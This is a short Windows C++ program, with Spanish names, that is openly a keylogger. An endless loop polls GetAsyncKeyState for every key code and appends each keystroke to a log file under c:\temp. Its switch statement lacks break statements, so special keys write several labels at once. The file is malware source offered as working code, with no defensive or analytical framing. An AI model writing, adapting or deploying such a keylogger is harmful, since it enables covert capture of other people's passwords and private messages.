#include <iostream>
#include <Windows.h>
#include <WinUser.h>
#include <fstream>
#pragma comment(lib, "User32.lib")

using namespace std;

void registrar();

int main()
{
    registrar();
    return 0;
}

void registrar()
{
    char tecla;

    for(;;)
    {
        for(tecla=8; tecla<=222; tecla++)
        {
            if(GetAsyncKeyState(tecla) == -32767)
            {
                ofstream saveKey("c:\\temp\\pulsaciones.txt", ios::app);

                switch(tecla)
                {
                    case 8: saveKey << "<BackSpace>";
                    case 13: saveKey << "<ENTER>\n";
                    case 27: saveKey << "<ESC>";
                    case 32: saveKey << " ";
                    case 127: saveKey << "<DEL>";
                    default: saveKey << tecla;
                }
                
            }
        }
    }
}

